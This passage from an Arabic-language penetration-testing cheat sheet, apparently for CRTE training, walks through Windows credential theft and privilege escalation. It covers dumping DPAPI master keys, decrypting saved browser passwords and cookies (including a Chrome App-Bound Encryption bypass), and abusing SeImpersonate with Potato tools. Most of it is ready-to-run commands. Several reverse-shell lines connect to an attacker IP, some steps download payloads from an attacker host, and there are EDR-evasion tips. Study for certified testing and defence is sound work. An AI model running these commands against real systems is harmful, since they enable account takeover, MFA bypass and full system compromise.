Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Local\Microsoft\Protect\

# Blobs متشفرة (Credential Manager / Vault)
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\<USER>\AppData\Roaming\Microsoft\Vault\
dir /a:h C:\Users\<USER>\AppData\Local\Microsoft\Credentials\
```

📌 **الشرح:** الملفات دي **hidden** فلازم `-Hidden` أو `/a:h`. جرّب `Roaming` و `Local` الاتنين. `<SID>` هو الـ Security Identifier بتاع اليوزر.

## طرق استخراج الـ Master Keys

| عندك إيه | الطريقة |
|---|---|
| **Domain Admin** | تسحب الـ Domain Backup Key ← تفك Master Keys كل اليوزرز |
| **Local Admin** | تقرا ذاكرة LSASS ← Master Keys اليوزرز اللي عاملين login |
| **Local Admin** | تقرا LSA Secret `DPAPI_SYSTEM` ← Master Keys بتاعة الجهاز (SYSTEM) |
| **باسورد / hash اليوزر** | تفك Master Keys بتاعته مباشرةً |
| **Session كاليوزر** | تطلب من الـ DC يفك الـ Master Key بـ RPC (MS-BKRP) |

```text
# 1) Domain Admin – Domain Backup Key
mimikatz # lsadump::backupkeys /system:<DC> /export
SharpDPAPI.exe backupkey /server:<DC.domain.local> /file:key.pvk

# 2) Local Admin – من ذاكرة LSASS
mimikatz # privilege::debug
mimikatz # sekurlsa::dpapi

# 3) Local Admin – DPAPI_SYSTEM (machine master keys)
mimikatz # lsadump::secrets /system:DPAPI_SYSTEM /export

# 4) معاك الباسورد
mimikatz # dpapi::masterkey /in:"C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /sid:<USER_SID> /password:<PASSWORD> /protected
SharpDPAPI.exe masterkeys /password:<PASSWORD>

# 5) جوه session اليوزر – اطلب من الـ DC
mimikatz # dpapi::masterkey /in:"C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /rpc
SharpDPAPI.exe masterkeys /rpc
```

📌 **الشرح:** كل طريقة بتديك Master Keys (GUID ← SHA1). بعدها تفك الـ blobs:

```text
mimikatz # dpapi::cred /in:C:\Users\<USER>\AppData\Roaming\Microsoft\Credentials\<FILE> /masterkey:<SHA1>
SharpDPAPI.exe credentials /pvk:key.pvk           # بالـ Domain Backup Key
SharpDPAPI.exe triage /password:<PASSWORD>        # كل حاجة مرة واحدة (credentials + vaults + certs)
SharpChrome.exe logins /pvk:key.pvk               # باسوردات Chrome / Edge
```

## البحث عن DPAPI Blobs في أي مكان

```powershell
SharpDPAPI.exe search /type:registry                         # الـ registry كله (أو /path:HKLM)
SharpDPAPI.exe search /type:folder /path:C:\Users\<USER>\AppData\
SharpDPAPI.exe search /type:file /path:C:\path\to\file
SharpDPAPI.exe search /type:base64 /base:<base64 string>
```

📌 **الشرح:** بيدوّر على البايتات `01 00 00 00 D0 8C 9D DF ...` (الـ header بتاع DPAPI blob) في الـ registry أو الملفات أو نص Base64 — برامج كتير بتخزّن بيانات متشفرة بـ DPAPI في أماكن مش معروفة.

## SharpDPAPI – من context اليوزر vs من context تاني

```powershell
# من context اليوزر اللي حفظ الـ credentials: الـ API بيفك على طول
SharpDPAPI.exe <command> /unprotect

# من context تاني (أدمن): محتاج الـ masterkey بتاع اليوزر
SharpDPAPI.exe <command>                       # يطلّعلك الـ GUID بتاع الـ masterkey المطلوب
SharpDPAPI.exe <command> {guid}:sha1_masterkey # الـ sha1 من dump الـ LSASS (حتى مع Credential Guard)
```

📌 **الشرح:** `/unprotect` بيستخدم `CryptUnprotectData()` — شغال بس لو إنت **نفس اليوزر**. لو إنت أدمن على الجهاز بس، لازم تجيب الـ **masterkey** بتاع اليوزر من ذاكرة LSASS (مثلًا بـ pypykatz على dump) وتديه للأداة بالصيغة `{guid}:sha1`.

---

# 🌐 Browser Credentials Extraction

المتصفحات من أغنى الأماكن بالـ credentials: باسوردات محفوظة، cookies (ممكن تعدّي بيها الـ MFA)، tokens، و history. القسم ده بيشرح إزاي البيانات دي متخزنة وإزاي تطلّعها.

## أماكن الملفات

| المتصفح | الفولدر | الملفات المهمة |
|---|---|---|
| **Chrome** | `%LOCALAPPDATA%\Google\Chrome\User Data\` | `Local State`، `Default\Login Data`، `Default\Network\Cookies`، `Default\Web Data`، `Default\History` |
| **Edge** | `%LOCALAPPDATA%\Microsoft\Edge\User Data\` | نفس ملفات Chrome (Chromium) |
| **Brave** | `%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data\` | نفس ملفات Chrome (Chromium) |
| **Opera** | `%APPDATA%\Opera Software\Opera Stable\` | نفس ملفات Chrome (Chromium) |
| **Firefox** | `%APPDATA%\Mozilla\Firefox\Profiles\<profile>\` | `logins.json`، `key4.db`، `cookies.sqlite`، `places.sqlite` |

📌 **الشرح:**
- `Login Data`: قاعدة بيانات SQLite فيها الباسوردات المحفوظة (متشفرة).
- `Cookies`: الـ session cookies (متشفرة) — لو سرقتها تقدر تدخل الحساب من غير باسورد ولا MFA لحد ما الـ session تنتهي.
- `Web Data`: بيانات الـ autofill (عناوين، كروت).
- `Local State`: ملف JSON فيه **المفتاح** اللي بيفك تشفير كل اللي فات.
- لو فيه أكتر من profile هتلاقي فولدرات `Profile 1` و `Profile 2` جنب `Default`.

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data","$env:LOCALAPPDATA\Microsoft\Edge\User Data" -Directory -ErrorAction SilentlyContinue | ?{ $_.Name -match '^(Default|Profile \d+)$' } | select FullName
Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory -ErrorAction SilentlyContinue
```

## إزاي Chrome بيشفّر (Chromium)

```mermaid
flowchart TD
    DP[DPAPI بتاع اليوزر] --> K10["Local State → os_crypt.encrypted_key<br/>(مفتاح AES متشفر بـ DPAPI)"]
    K10 --> V10["v10 / v11 blobs<br/>AES-256-GCM"]
    SYS[DPAPI بتاع SYSTEM + DPAPI اليوزر<br/>+ Elevation Service] --> K20["Local State → os_crypt.app_bound_encrypted_key"]
    K20 --> V20["v20 blobs – App-Bound Encryption<br/>(Chrome 127+)"]
    V10 --> PW[الباسوردات / الـ cookies]
    V20 --> PW
```

📌 **الشرح:**
- **v10 / v11 (القديم):** كل باسورد متشفر بـ **AES-256-GCM** بمفتاح واحد. المفتاح ده متخزن في `Local State` ومتشفر بـ **DPAPI بتاع اليوزر**. يعني أي process شغال كنفس اليوزر (أو معاه الـ DPAPI master key بتاعه) يقدر يفك كل حاجة.
- **v20 – App-Bound Encryption (Chrome 127+، يوليو 2024):** جوجل ضافت طبقة: المفتاح متشفر بـ DPAPI بتاع **SYSTEM** وبتاع اليوزر، وفكّه بيحصل عن طريق **Elevation Service** (خدمة شغالة كـ SYSTEM) اللي بتتأكد إن اللي بيطلب هو Chrome نفسه. فبقى محتاج **SYSTEM / admin** أو تشتغل **من جوه process المتصفح** نفسه.
- أول 3 بايتات من أي قيمة متشفرة بتقولك النوع: `v10` أو `v11` أو `v20`.
- **Edge** و **Brave** ليهم نفس الفكرة بأسماء خدمات مختلفة.

## SharpChrome (جزء من SharpDPAPI)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpDPAPI-181717?logo=github)](https://github.com/GhostPack/SharpDPAPI)

```powershell
.\SharpChrome.exe logins                         # باسوردات Chrome لليوزر الحالي
.\SharpChrome.exe logins /browser:edge           # Edge
.\SharpChrome.exe cookies /browser:chrome        # الـ cookies
.\SharpChrome.exe cookies /url:"github.com" /format:json   # cookies موقع معيّن بصيغة JSON
.\SharpChrome.exe statekeys                      # المفتاح بتاع Local State بس
.\SharpChrome.exe logins /pvk:key.pvk            # offline بالـ Domain Backup Key (لأي يوزر)
.\SharpChrome.exe logins /password:<PASSWORD>    # offline بباسورد اليوزر
```

📌 **الشرح:** بيفك `Local State` بـ DPAPI ويقرا `Login Data` و `Cookies`. لو إنت نفس اليوزر بيشتغل على طول. لو بتحاول تفك بيانات **يوزر تاني** (بعد ما بقيت admin)، ادّيله الـ Domain Backup Key (`/pvk`) أو باسورد اليوزر أو الـ master keys (القسم بتاع DPAPI فوق). خيار `/format:json` في الـ cookies بيطلّع صيغة تقدر تستوردها في المتصفح بتاعك بإضافة زي Cookie-Editor.

## HackBrowserData

[![GitHub](https://img.shields.io/badge/GitHub-moonD4rk%2FHackBrowserData-181717?logo=github)](https://github.com/moonD4rk/HackBrowserData)

```powershell
.\hack-browser-data.exe -b all -f json --dir results      # كل المتصفحات، كل البيانات
.\hack-browser-data.exe -b chrome -f csv --dir results
.\hack-browser-data.exe -b edge --zip                     # يضغط النتايج
```

📌 **الشرح:** أداة Go بتدعم متصفحات كتير (Chromium و Firefox) وبتطلّع: passwords و cookies و history و bookmarks و downloads و الكروت و localStorage، وبتحفظ كل نوع في ملف منفصل. `-b` المتصفح، `-f` الصيغة، `--dir` فولدر النتايج.

## LaZagne

[![GitHub](https://img.shields.io/badge/GitHub-AlessandroZ%2FLaZagne-181717?logo=github)](https://github.com/AlessandroZ/LaZagne)

```powershell
.\LaZagne.exe browsers
.\LaZagne.exe browsers -oJ -output C:\Users\Public\out
```

📌 **الشرح:** module الـ browsers بيطلّع الباسوردات من Chromium و Firefox وغيرهم. `-oJ` بيحفظ النتيجة JSON.

## App-Bound Encryption (v20)

[![GitHub](https://img.shields.io/badge/GitHub-xaitax%2FChrome--App--Bound--Encryption--Decryption-181717?logo=github)](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)

📌 **الشرح:** لو الـ cookies أو الباسوردات بتبدأ بـ `v20`، الأدوات القديمة هتطلّع بيانات فاضية أو غلط. فيه طريقتين:
1. **من جوه المتصفح:** الأداة دي بتعمل inject في process المتصفح نفسه وبتطلب من الـ Elevation Service يفك المفتاح، فالخدمة بتفتكر إن الطلب جاي من Chrome. بتدعم Chrome و Edge و Brave. الأوامر بتتغير مع كل نسخة، فراجع الـ README.
2. **كـ SYSTEM:** لو إنت SYSTEM، تقدر تفك طبقة الـ SYSTEM DPAPI وبعدين طبقة اليوزر (لازم تبقى في context اليوزر أو معاك الـ master key بتاعه).

⚠️ App-Bound Encryption اتعمل مخصوص عشان يصعّب الـ infostealers، فأي أداة بتعمل كده **EDR غالبًا هيمسكها**.

### ChromElevator (اللي بيستخدمه CRTE)

```powershell
chromelevator_x64.exe all          # أو edge / chrome
# الناتج: C:\Users\<user>\output\<browser>\<profile>\passwords.json (و cookies ...)
```

📌 **إزاي بيشتغل (التغييرات الـ 3 في App-Bound):**
1. **طبقة SYSTEM DPAPI زيادة:** الـ masterkey (`app_bound_encrypted_key`) متشفّر بـ DPAPI اليوزر **وكمان** بـ SYSTEM DPAPI.
2. **Delegated decryption:** الفك بيتعمل في خدمة SYSTEM اسمها **Chrome Elevation Service** (COM).
3. **Path validation:** الخدمة بتتأكد إن الطلب جاي من مسار المتصفح الأصلي.

الأداة بتشغّل process المتصفح **suspended** وتحقن payload فيه ← الطلب يطلع "من المتصفح" ← الخدمة ترجّع مفتاح **AES-256** ← بيفك الـ SQLite (passwords/cookies).

## Firefox

[![GitHub](https://img.shields.io/badge/GitHub-unode%2Ffirefox__decrypt-181717?logo=github)](https://github.com/unode/firefox_decrypt)
[![GitHub](https://img.shields.io/badge/GitHub-lclevy%2Ffirepwd-181717?logo=github)](https://github.com/lclevy/firepwd)

```powershell
# انسخ ملفات الـ profile لجهازك
copy "$env:APPDATA\Mozilla\Firefox\Profiles\<profile>\logins.json" C:\Users\Public\ff\
copy "$env:APPDATA\Mozilla\Firefox\Profiles\<profile>\key4.db"     C:\Users\Public\ff\
copy "$env:APPDATA\Mozilla\Firefox\Profiles\<profile>\cert9.db"    C:\Users\Public\ff\
```

```bash
python3 firefox_decrypt.py ./ff/
python3 firepwd.py -d ./ff/
```

📌 **الشرح:** Firefox **مش بيستخدم DPAPI**: الباسوردات في `logins.json` متشفرة بمفتاح متخزن في `key4.db` (NSS). لو اليوزر **مش عامل Primary Password** (الافتراضي)، المفتاح بيتفك من غير أي باسورد، فبتنسخ الملفات وتفكها **offline** على جهازك. لو فيه Primary Password، الأداة هتطلبه (ممكن تعمل له crack).

## يدوي: قراءة الـ SQLite

```powershell
# Login Data بيبقى مقفول والمتصفح شغال – انسخه الأول
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" C:\Users\Public\ld.db
```

```bash
sqlite3 ld.db "SELECT origin_url, username_value FROM logins;"
sqlite3 History "SELECT url, title, datetime(last_visit_time/1000000-11644473600,'unixepoch') FROM urls ORDER BY last_visit_time DESC LIMIT 50;"
```

📌 **الشرح:** حتى من غير فك التشفير، `Login Data` بيكشف **المواقع وأسماء اليوزرز** clear text (الباسورد بس اللي متشفر) — ودي معلومة مهمة: بتعرف اليوزر عنده حسابات على أنهي أنظمة داخلية. و `History` بيكشف الـ URLs الداخلية (لوحات إدارة، Jenkins، SharePoint ...).

🕵️ **OPSEC:** قراءة `Login Data` و `Cookies` و `Local State` من process **مش المتصفح** بقت من أشهر detections الـ EDR (سلوك infostealer). نسخ الملفات وفكها offline أهدى من تشغيل الأداة على الجهاز.

---

# 6️⃣ Token Privileges Abuse

## الفكرة

كل process ليه **Access Token** فيه الـ privileges بتاعته. بعض الـ privileges لو موجودة (حتى لو `Disabled`) بتوصلك لـ SYSTEM مباشرةً. حسابات الخدمات (IIS `iis apppool\*`، MSSQL `nt service\mssql*`، `LOCAL SERVICE`، `NETWORK SERVICE`) غالبًا معاها **SeImpersonatePrivilege**.

```powershell
whoami /priv
```

| الـ Privilege | بيسمح بإيه | الاستغلال |
|---|---|---|
| **SeImpersonatePrivilege** | تنتحل token أي حد يعمل authenticate عليك | Potatoes ← SYSTEM |
| **SeAssignPrimaryTokenPrivilege** | تشغّل process بـ token تاني | Potatoes ← SYSTEM |
| **SeBackupPrivilege** | تقرا أي ملف بغض النظر عن الـ ACL | تسحب SAM / SYSTEM / NTDS.dit |
| **SeRestorePrivilege** | تكتب أي ملف بغض النظر عن الـ ACL | تستبدل binary بيشتغل كـ SYSTEM |
| **SeTakeOwnershipPrivilege** | تبقى owner لأي object | `takeown` وبعدين تدّي نفسك Full Control |
| **SeDebugPrivilege** | تفتح أي process (حتى SYSTEM) | dump LSASS / inject في process بتاع SYSTEM / shell كـ SYSTEM (psgetsystem) |
| **SeLoadDriverPrivilege** | تحمّل kernel driver | تحمّل driver فيه ثغرة ← kernel code execution |
| **SeManageVolumePrivilege** | تحكم كامل في الـ volume | تدّي نفسك write على `C:\` ← DLL hijack في System32 |

📌 **ملاحظة:** `Disabled` في `whoami /priv` معناها الـ privilege موجود بس مش مفعّل — الأدوات بتفعّله بنفسها، المهم إنه **موجود**.

---

## SeImpersonatePrivilege – Potatoes 🥔

### إزاي بتشتغل؟

الفكرة العامة في كل الـ Potatoes: تخلّي process شغال كـ **SYSTEM** يعمل **authenticate** على حاجة إنت متحكم فيها (named pipe أو RPC server محلي)، وبما إن معاك SeImpersonate، تاخد الـ token بتاعه وتشغّل بيه أي أمر.

| الأداة | بتشتغل على | الطريقة |
|---|---|---|
| **PrintSpoofer** | Win10 / Server 2016-2019 | Print Spooler بيتصل بـ named pipe بتاعك |
| **GodPotato** | Win8 → Win11 / Server 2012 → 2022 | ثغرة في RPCSS / DCOM — الأشمل حاليًا |
| **JuicyPotatoNG** | Win10 / 11 / Server 2019-2022 | DCOM + Kerberos/NTLM محلي |
| **SweetPotato** | مجموعة من كل التكنيكات | بيجرّب PrintSpoofer / EfsRpc / DCOM |
| **RoguePotato** | Win10 1809+ / Server 2019 | محتاج تتحكم في بورت 135 على جهاز تاني |
| **JuicyPotato (القديم)** | لحد Win10 1803 / Server 2016 | DCOM CLSIDs — مش شغال على الأحدث |

### PrintSpoofer

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FPrintSpoofer-181717?logo=github)](https://github.com/itm4n/PrintSpoofer)

```powershell
iwr -uri "https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe" -OutFile PrintSpoofer64.exe

.\PrintSpoofer64.exe -i -c cmd                                       # shell تفاعلي كـ SYSTEM (لو عندك console)
.\PrintSpoofer64.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" # reverse shell كـ SYSTEM
```

📌 **الشرح:** بيستغل إن خدمة **Print Spooler** (شغالة كـ SYSTEM) ممكن تتجبر تتصل بـ named pipe إنت عامله، فيمسك الـ token بتاعها. `-i` تفاعلي في نفس الـ console، `-c` الأمر اللي يتنفذ. ⚠️ محتاج خدمة Spooler تكون شغالة.

### GodPotato

[![GitHub](https://img.shields.io/badge/GitHub-BeichenDream%2FGodPotato-181717?logo=github)](https://github.com/BeichenDream/GodPotato)

```powershell
iwr -uri "https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe" -OutFile GodPotato-NET4.exe

.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd"
```

📌 **الشرح:** بيستغل مشكلة في طريقة تعامل **RPCSS** مع الـ OXID — شغال على أغلب الإصدارات من 2012 لحد 2022 / Win11. اختار النسخة حسب الـ .NET المتسطب: `NET2` و `NET35` و `NET4` (اعرف الـ .NET بـ `dir C:\Windows\Microsoft.NET\Framework64\`).

### JuicyPotatoNG

[![GitHub](https://img.shields.io/badge/GitHub-antonioCoco%2FJuicyPotatoNG-181717?logo=github)](https://github.com/antonioCoco/JuicyPotatoNG)

```powershell
.\JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c C:\Users\Public\nc64.exe <IP> <PORT> -e cmd"
```

📌 **الشرح:** نسخة جديدة من JuicyPotato شغالة على الإصدارات الحديثة. `-t *` جرّب الطريقتين (CreateProcessWithToken و CreateProcessAsUser)، `-p` البرنامج، `-a` الـ arguments.

### SweetPotato

[![GitHub](https://img.shields.io/badge/GitHub-CCob%2FSweetPotato-181717?logo=github)](https://github.com/CCob/SweetPotato)

```powershell
.\SweetPotato.exe -p C:\Windows\System32\cmd.exe -a "/c whoami > C:\Users\Public\out.txt"
```

📌 **الشرح:** بيجمع أكتر من تكنيك في أداة واحدة وبيجرّبهم.

### RoguePotato

[![GitHub](https://img.shields.io/badge/GitHub-antonioCoco%2FRoguePotato-181717?logo=github)](https://github.com/antonioCoco/RoguePotato)

```bash
# على جهازك (attacker): حوّل بورت 135 للضحية على بورت 9999
sudo socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```

```powershell
# على الضحية
.\RoguePotato.exe -r <ATTACKER_IP> -e "C:\Users\Public\nc64.exe <ATTACKER_IP> <PORT> -e cmd" -l 9999
```

📌 **الشرح:** ويندوز الحديث مبيسمحش يتعمل OXID resolve على بورت غير 135، فبتشغّل redirector على جهازك (بورت 135) يرجّع الطلب للضحية على بورت إنت مختاره.

---

## سيناريو: الـ SeImpersonate مش موجود (Restricted Token) ← FullPowers ← Potato

[![GitHub](https://img.shields.io/badge/GitHub-itm4n%2FFullPowers-181717?logo=github)](https://github.com/itm4n/FullPowers)

📌 **الموقف:** وصلت لـ shell بحساب `LOCAL SERVICE` أو `NETWORK SERVICE`، ومستني تلاقي SeImpersonatePrivilege عشان تشغّل Potato، بس `whoami /priv` بيطلع privilege أو اتنين بس. الحساب نفسه من حقه الـ privilege، لكن الـ service متظبطة تشتغل بـ **token متفلتر** (privileges أقل من الافتراضي)، والـ shell بتاعك ورث الـ token ده.

```mermaid
flowchart TD
    A[Shell بحساب LOCAL SERVICE<br/>أو NETWORK SERVICE] --> B{SeImpersonate موجود<br/>في whoami /priv ؟}
    B -- أيوه --> P[Potato<br/>GodPotato / PrintSpoofer]
    B -- لأ: token متفلتر --> F[FullPowers أو scheduled task<br/>بنفس الحساب]
    F --> N[Process جديد بالـ privileges الافتراضية<br/>ومعاها SeImpersonate]
    N --> P
    P --> S[NT AUTHORITY\SYSTEM]
```

📌 **ليه الـ Task Scheduler بيرجّعها:** أي حساب يقدر يعمل scheduled task لنفسه. الـ process بتاع الـ task بيبدأ من خدمة Task Scheduler، مش من الـ service المتفلترة، فبياخد الـ privileges الافتراضية للحساب. الاستثناء هو **SeImpersonate**: مبترجعش غير لو الـ task طلبتها بالاسم في `RequiredPrivileges`.

#### 1) اتأكد إن دي حالتك

```powershell
whoami                    # لازم local service أو network service
whoami /priv              # SeImpersonatePrivilege مش في القايمة خالص

# هات اسم الـ service من الـ PID بتاع الـ process، وشوف الـ privileges المسموحة ليها
tasklist /svc /fi "PID eq <PID>"
sc.exe qprivs <SERVICE_NAME>
```

مثال على token متفلتر:

```text
Privilege Name          Description              State
======================= ======================== =======
SeChangeNotifyPrivilege Bypass traverse checking Enabled
SeCreateGlobalPrivilege Create global objects    Enabled
```

📌 **ملاحظة:** فرّق بين **Disabled** و**مش موجود**. لو SeImpersonate مكتوب قدامه `Disabled` يبقى هو معاك، وشغّل الـ Potato على طول. السيناريو ده للحالة اللي السطر نفسه مش ظاهر فيها.

#### 2) رجّع الـ privileges بـ FullPowers

```powershell
# shell تفاعلي في نفس الـ console
.\FullPowers.exe

# لو معاك reverse shell: افتح واحد جديد واخرج
.\FullPowers.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" -z
```

📌 **الشرح:** `-c` الأمر اللي يشتغل بالـ token الجديد (الافتراضي `cmd.exe`)، و`-z` يعمل الـ process ويخرج من غير تفاعل، و`-x` يحاول ياخد مجموعة privileges أوسع (ممكن يفشل مع `NETWORK SERVICE`)، و`-v` للـ debugging. الـ privileges بترجع في **الـ process الجديد بس**، والـ shell القديم بيفضل متفلتر، فكمّل من الجديد.

#### 3) نفس الفكرة يدوي من غير FullPowers

```powershell
$privs = "SeAssignPrimaryTokenPrivilege","SeIncreaseQuotaPrivilege","SeImpersonatePrivilege","SeChangeNotifyPrivilege","SeCreateGlobalPrivilege"
# لو إنت NETWORK SERVICE: خلي الـ UserId يبقى "NT AUTHORITY\NETWORKSERVICE"
$principal = New-ScheduledTaskPrincipal -UserId "LOCALSERVICE" -LogonType ServiceAccount -RequiredPrivilege $privs
$action = New-ScheduledTaskAction -Execute "C:\Users\Public\nc64.exe" -Argument "<IP> <PORT> -e cmd"

Register-ScheduledTask -TaskName "<TASK_NAME>" -Action $action -Principal $principal
Start-ScheduledTask -TaskName "<TASK_NAME>"

# بعد ما الـ shell يوصل
Unregister-ScheduledTask -TaskName "<TASK_NAME>" -Confirm:$false
```

📌 **الشرح:** السطر المهم هو `-RequiredPrivilege`. من غيره هترجع privileges زي SeAssignPrimaryToken، بس من غير SeImpersonate.

#### 4) اتأكد وكمّل لـ SYSTEM

```powershell
# في الـ shell الجديد
whoami /priv              # دلوقتي SeImpersonatePrivilege ظاهر
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\GodPotato-NET4.exe -cmd "C:\Users\Public\nc64.exe <IP> <PORT2> -e cmd"
```

من هنا إنت في سيناريو SeImpersonate العادي: اختار الـ Potato المناسب لإصدار الويندوز من الجدول اللي فوق.

⚠️ **حدود السيناريو:** FullPowers معمول لـ `LOCAL SERVICE` و `NETWORK SERVICE` بس. لو الخدمة شغالة بحساب domain زي `svc_sql`، روح للسيناريو اللي بعده. مش ليوزر عادي، لأن الـ task بترجّع اللي الحساب أصلًا من حقه ومبتزودش عليه. ولو الأداة فشلت، شوف الأول الحساب يقدر يسجّل task ولا لأ.

🕵️ **OPSEC:** 🟡 لو عملتها يدوي ومسحت الـ task، و🔴 لو نزّلت FullPowers و Potato على الـ disk لأنهم أدوات معروفة. إنشاء الـ task بيتسجل كـ **4698** ومسحها **4699** (لو auditing الـ Other Object Access Events شغال)، وكمان **106** و **141** في `Microsoft-Windows-TaskScheduler/Operational`. وللـ blue team: حساب service بيسجّل task لنفسه وبعدها يظهر process كـ SYSTEM حاجة تستاهل alert.

> 🧪 **مثال تطبيقي:** ثغرة في خدمة UPnP Device Host (`upnphost`) ادّتنا shell كـ `nt authority\local service` ← `whoami /priv` فيه `SeChangeNotifyPrivilege` و `SeCreateGlobalPrivilege` بس ← `FullPowers.exe -c "C:\Users\Public\nc64.exe <IP> <PORT> -e cmd" -z` ← shell جديد فيه `SeImpersonatePrivilege  Enabled` ← `GodPotato-NET4.exe -cmd "cmd /c whoami"` ← `nt authority\system`.

🔗 **المصادر:** [FullPowers (itm4n)](https://github.com/itm4n/FullPowers)، [Give Me Back My Privileges! Please? (itm4n)](https://itm4n.github.io/localservice-privileges/)، [HackTricks – Abusing Tokens](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html)

---

## سيناريو: MSSQL بحساب domain و Restricted Token ← استرجاع الـ Token بـ Named Pipe ← GodPotato

[![GitHub](https://img.shields.io/badge/GitHub-googleprojectzero%2FNtObjectManager-181717?logo=github)](https://github.com/googleprojectzero/sandbox-attacksurface-analysis-tools)
[![GitHub](https://img.shields.io/badge/GitHub-BeichenDream%2FGodPotato-181717?logo=github)](https://github.com/BeichenDream/GodPotato)

📌 **الموقف:** خدت shell من `xp_cmdshell`، والـ MSSQL شغال بـ **حساب domain** زي `<DOMAIN>\svc_sql`، و `whoami /priv` مفيهوش SeImpersonatePrivilege. الخدمة شغالة بـ token متفلتر زي السيناريو اللي فات، بس FullPowers مش هينفع هنا لأنه معمول للحسابين المدمجين بس.

**أستخدم إيه إمتى؟**

| الحساب اللي معاك | SeImpersonate في `whoami /priv` | الطريقة |
|---|---|---|
| أي service account | موجود (حتى لو `Disabled`) | Potato على طول |
| `LOCAL SERVICE` / `NETWORK SERVICE` | مش موجود | FullPowers أو scheduled task (السيناريو اللي فات) |
| حساب domain لخدمة (زي `svc_sql`) | مش موجود | استرجاع الـ token بـ named pipe (السيناريو ده) |
| حساب domain لخدمة ومعاك الباسورد | مش موجود | RunasCs بـ logon type 5 (آخر السيناريو) |

📌 **ليه بتنفع:** لما الخدمة بتبدأ، ويندوز بيعمل logon session للحساب، و **LSASS** بيحتفظ بأول token اتعمل فيها. الـ token ده هو الأصلي قبل الفلترة. لما تفتح named pipe عن طريق `\\localhost\pipe\...` الاتصال بيعدّي على **SMB**، والـ SMB client شغال في الـ kernel وبيعمل authentication بالـ token المحفوظ للـ session، مش بالـ token بتاع الـ process بتاعك. فلما الـ pipe بتاعك يعمل impersonate للـ client، بتاخد الـ token الأصلي.

![مسار السيناريو خطوة بخطوة](images/diag-lpe-pipe-flow-ar.png)
*المسار كله: أول 3 خطوات بالـ token المتفلتر، ومن الخطوة 4 معاك الـ token الأصلي اللي فيه SeImpersonate*

#### 1) جهّز الـ module على جهازك وانقله

```powershell
# على جهازك في pwsh
Save-Module -Name NtObjectManager -Path .
Compress-Archive -Path ./NtObjectManager/* -DestinationPath ./NtObjectManager.zip
```

```powershell
# على الضحية
cd C:\ProgramData
iwr http://<ATTACKER_IP>/NtObjectManager.zip -OutFile NtObjectManager.zip
Expand-Archive NtObjectManager.zip -DestinationPath .
cd .\<VERSION>            # فولدر باسم الإصدار، مثلًا 2.0.1
Import-Module .\NtObjectManager.psm1
```

💡 **لو PowerShell Gallery مش متاح:** اعمل build للـ module بنفسك من الـ repo في Visual Studio بإعداد **Release**.

#### 2) هات الـ token الأصلي

```powershell
$pipe = New-NtNamedPipeFile \\.\pipe\<PIPE_NAME> -Win32Path
$job = Start-Job { $pipe.Listen() }

# لازم localhost عشان الاتصال يعدّي على SMB
$file = Get-NtFile \\localhost\pipe\<PIPE_NAME> -Win32Path
$token = Use-NtObject($pipe.Impersonate()) { Get-NtToken -Impersonation }

# اتأكد إن SeImpersonatePrivilege موجود
$token.Privileges | ft Name, Attributes, DisplayName
```

📌 **الشرح:** `New-NtNamedPipeFile` بيعمل الـ pipe، و`Start-Job` بيخليه يستنى في الخلفية عشان الـ shell ميقفش، و`Get-NtFile` هو الـ client اللي بيتصل. `Impersonate()` بينتحل الـ client، و`Get-NtToken -Impersonation` بياخد نسخة من الـ token. لو كتبت `\\.\pipe\` بدل `\\localhost\pipe\` في الاتصال، مش هيعدّي على SMB ومش هتاخد الـ token الأصلي.

![الـ token قبل وبعد الـ named pipe](images/diag-lpe-pipe-tokens.png)
*نفس الحساب بـ token مختلف: الـ shell من غير SeImpersonate، والـ token الراجع من الـ pipe فيه (رسم توضيحي، والـ output مختصر من مقال 0xdf)*

#### 3) جرّب الـ token وبعدين SYSTEM

```powershell
# الـ output مش بيظهر في الـ shell، فاكتبه في ملف
New-Win32Process -CommandLine 'cmd.exe /c whoami /priv > C:\ProgramData\out.txt 2>&1' -Token $token
type C:\ProgramData\out.txt

# shell.ps1 = PowerShell reverse shell
iwr http://<ATTACKER_IP>/GodPotato-NET4.exe -OutFile C:\ProgramData\gp.exe
iwr http://<ATTACKER_IP>/shell.ps1 -OutFile C:\ProgramData\shell.ps1
New-Win32Process -CommandLine 'C:\ProgramData\gp.exe -cmd "powershell -ep bypass -File C:\ProgramData\shell.ps1"' -Token $token
```

📌 **الشرح:** `New-Win32Process -Token` بيشغّل process جديد بالـ token الأصلي، والـ shell الأول بيفضل متفلتر. عشان كده GodPotato لازم يتشغّل من هنا بالـ `-Token`، مش من الـ shell مباشرةً. الـ reverse shell بيوصلك كـ `nt authority\system`.

![من الـ token لـ SYSTEM](images/diag-lpe-pipe-system.png)
*GodPotato بيشتغل بالـ token الراجع، والـ reverse shell بيوصل كـ SYSTEM (رسم توضيحي، والـ output مختصر من مقال 0xdf)*

#### بديل: لو معاك باسورد الحساب

```powershell
